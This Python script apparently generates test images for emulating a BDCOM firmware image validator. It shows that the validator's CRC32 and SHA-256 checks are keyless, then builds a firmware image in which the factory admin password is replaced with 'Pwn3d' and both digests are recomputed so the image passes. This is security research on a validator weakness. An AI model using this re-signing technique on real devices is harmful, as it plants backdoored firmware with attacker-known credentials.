#!/usr/bin/env python3
"""Build the test images for emu_check_image.py from the vendor BDCOM .bin (BDCO container).

Container: 0x2040-byte header, 57 RAR chunks, then a TLV tail
[key u32 BE][len u32 BE, includes the 8-byte header][value] ... and, as the last 64 bytes,
the lowercase ASCII-hex SHA-256 of every byte before them.

The vendor image validator (flash VA 0x80266044) walks the TLV tail, stops at the TLV with
key 0xC and compares the first 4 bytes of that TLV's value with
    crc32_raw(buf[0 : offset_of_TLV_0xC])        (poly 0xEDB88320, init 0xFFFFFFFF, no final xor)
Both integrity values (this CRC and the SHA-256 trailer) are plain, key-less digests, so an
attacker "re-signs" a modified image by recomputing them.

Usage: craft_images.py <vendor.bin> <out_dir>
"""
import hashlib
import struct
import sys
import zlib
from pathlib import Path


def crc_raw(data: bytes) -> int:
    """CRC-32 exactly as the vendor routine at 0x80260810 returns it (no final xor)."""
    return zlib.crc32(data) & 0xFFFFFFFF ^ 0xFFFFFFFF


def resign_sha(data: bytes) -> bytes:
    return data[:-64] + hashlib.sha256(data[:-64]).hexdigest().encode()


def tlv_tail(data: bytes):
    start = struct.unpack_from(">I", data, 0x10)[0] + struct.unpack_from(">I", data, 0x14)[0]
    pos, out = start, []
    while pos + 8 <= len(data) - 64:
        key, ln = struct.unpack_from(">II", data, pos)
        if ln < 8:
            break
        out.append((key, pos, ln))
        pos += ln
    return out, pos          # pos = offset of the 64-byte SHA-256 field


def refix_crc(prefix: bytes, crc_tlv: int) -> bytes:
    b = bytearray(prefix)
    b[crc_tlv + 8:crc_tlv + 12] = struct.pack(">I", crc_raw(bytes(b[:crc_tlv])))
    return bytes(b)


def main():
    src, out = Path(sys.argv[1]), Path(sys.argv[2])
    out.mkdir(parents=True, exist_ok=True)
    d = src.read_bytes()
    assert d[:4] == b"BDCO"
    tlvs, sha_off = tlv_tail(d)
    crc_tlv = next(p for k, p, _ in tlvs if k == 0xC)
    img_end = crc_tlv + 0xC                       # end of the TLV 0xC record
    assert d[-64:] == hashlib.sha256(d[:sha_off]).hexdigest().encode(), "vendor SHA-256 trailer mismatch"
    assert struct.unpack_from(">I", d, crc_tlv + 8)[0] == crc_raw(d[:crc_tlv]), "vendor CRC32 mismatch"
    print(f"vendor: {len(d)} bytes; TLVs " + ", ".join(f"{k:#x}@{p:#x}(len {ln:#x})" for k, p, ln in tlvs)
          + f"; SHA-256 field @{sha_off:#x}")
    print(f"stored CRC32 in TLV 0xC = crc32_raw(file[0:{crc_tlv:#x}]) = {crc_raw(d[:crc_tlv]):08x} (verified)")
    print(f"validator input = file[0:{img_end:#x}] ({img_end} bytes); the rest of the file "
          f"(TLV 0xA/0xD + SHA-256 field, {len(d) - img_end} bytes) lies outside the CRC range")

    # Same-length edit inside TLV 1 (factory default configuration shipped in the image):
    # the factory admin password becomes an attacker-chosen one.
    old, new = b"username admin password 0 admin", b"username admin password 0 Pwn3d"
    assert d.count(old) == 2 and d[:img_end].count(old) == 1     # TLV 1 and TLV 0xD each carry a copy
    tampered_prefix = d[:img_end].replace(old, new)
    assert len(tampered_prefix) == img_end

    cases = {
        # (name, bytes, note)
        "vendor_prefix.bin": (d[:img_end], "untouched image part the validator is fed"),
        "tampered_nocrc.bin": (tampered_prefix, "TLV 1 edited, CRC field left as is"),
        "tampered_recrc.bin": (refix_crc(tampered_prefix, crc_tlv), "TLV 1 edited + CRC field recomputed"),
        "bad_magic_recrc.bin": (refix_crc(b"BDCX" + d[4:img_end], crc_tlv), "magic BDCX + CRC recomputed"),
        "zero_version_recrc.bin": (refix_crc(d[:4] + b"\0\0\0\0" + d[8:img_end], crc_tlv), "header version 0 + CRC recomputed"),
        "no_crc_tlv.bin": (d[:crc_tlv], "TLV 0xC record removed"),
        "short.bin": (d[:0x203F], "shorter than the 0x2040-byte header"),
        "vendor_full.bin": (d, "whole vendor file (7,121,543 bytes) given as length"),
        "tampered_full_resigned.bin": (resign_sha(refix_crc(tampered_prefix, crc_tlv) + d[img_end:]),
                                       "tampered_recrc + remaining TLVs + SHA-256 field recomputed"),
    }
    for name, (blob, note) in cases.items():
        (out / name).write_bytes(blob)
        print(f"{name:28s} {len(blob):8d} bytes  sha256={hashlib.sha256(blob).hexdigest()[:16]}...  {note}")
    full = (out / "tampered_full_resigned.bin").read_bytes()
    print(f"tampered_full_resigned.bin: last 64 bytes = {full[-64:].decode()!r} "
          f"= sha256(file[:{len(full) - 64:#x}]) -> attacker-recomputed trailer")


if __name__ == "__main__":
    main()
